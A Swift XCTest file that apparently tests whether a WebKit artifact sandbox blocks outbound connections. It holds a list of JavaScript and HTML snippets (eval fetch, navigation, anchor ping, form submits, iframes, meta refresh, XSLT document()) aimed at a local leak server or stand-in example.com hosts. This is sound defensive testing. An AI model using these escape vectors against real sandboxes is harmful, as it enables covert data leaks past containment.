import WebKit
import XCTest
@testable import TachyonAI

/// Temporary: finds which way out opens a connection without sending anything.
@MainActor
final class DNSSpikeTests: XCTestCase {
    static let ways: [(String, String)] = [
        ("nothing", "<p>x"),
        ("eval", "<script>eval(`fetch('@', {mode: 'no-cors'})`)</script>"),
        ("location", "<script>location.href = '@'</script>"),
        ("location-replace", "<script>location.replace('@')</script>"),
        ("top-location", "<script>top.location = '@'</script>"),
        ("window-open", "<script>window.open('@')</script>"),
        ("anchor-click", "<script>const a = document.createElement('a'); a.href = '@'; document.body.append(a); a.click()</script>"),
        ("anchor-blank", "<script>const a = document.createElement('a'); a.href = '@'; document.body.append(a); a.target = '_blank'; a.click()</script>"),
        ("anchor-ping", "<script>const a = document.createElement('a'); a.href = '#x'; a.ping = '@'; document.body.append(a); a.click()</script>"),
        ("anchor-download", "<script>const a = document.createElement('a'); a.href = '@'; document.body.append(a); a.download = 'x'; a.click()</script>"),
        ("anchor-mousedown", "<script>const a = document.createElement('a'); a.href = '@'; document.body.append(a); a.textContent = 'x'; a.dispatchEvent(new MouseEvent('mousedown', {bubbles: true}))</script>"),
        ("form-get", "<script>const f = document.createElement('form'); f.action = '@'; document.body.append(f); f.submit()</script>"),
        ("form-post-blank", "<script>const f = document.createElement('form'); f.action = '@'; document.body.append(f); f.method = 'post'; f.target = '_blank'; f.submit()</script>"),
        ("form-post", "<script>const f = document.createElement('form'); f.action = '@'; document.body.append(f); f.method = 'post'; f.submit()</script>"),
        ("blank-frame", "<script>const f = document.createElement('iframe'); document.body.append(f); f.contentWindow.fetch('@', {mode: 'no-cors'})</script>"),
        ("frame-location", "<script>const f = document.createElement('iframe'); document.body.append(f); f.contentWindow.location = '@'</script>"),
        ("meta-refresh", "<meta http-equiv=refresh content='0;url=@'>"),
        ("xslt", "<script>const p = new DOMParser(), x = new XSLTProcessor(); x.importStylesheet(p.parseFromString(`<xsl:stylesheet version='1.0' xmlns:xsl='http://www.w3.org/1999/XSL/Transform'><xsl:template match='/'><r><xsl:copy-of select=\"document('@')\"/></r></xsl:template></xsl:stylesheet>`, 'text/xml')); x.transformToFragment(p.parseFromString('<a/>', 'text/xml'), document)</script>"),
    ]

    func testWhichWayConnects() async throws {
        for (name, html) in Self.ways {
            for host in ["localhost", "127.0.0.1", "HOST"] {
                for lockdown in [true] {
                    let server = try await LeakServer.start()
                    let url = server.url(for: name).absoluteString.replacingOccurrences(of: "localhost:", with: host == "HOST" ? "inside-\(name).example.com:" : "\(host):")
                    let filled = "<!doctype html><body>" + html
                        .replacingOccurrences(of: "S@", with: url.replacingOccurrences(of: "http:", with: "https:"))
                        .replacingOccurrences(of: "@", with: url)
                    let box = try await ArtifactSandbox(html: filled, lockdown: lockdown)
                    let problems = await box.load(settling: .zero)
                    try await Task.sleep(for: .seconds(4))
                    print("WAY", name, host, "lockdown:", lockdown, "seen:", server.names.sorted(), "problems:", problems)
                    withExtendedLifetime(box) {}
                }
            }
        }
    }
}
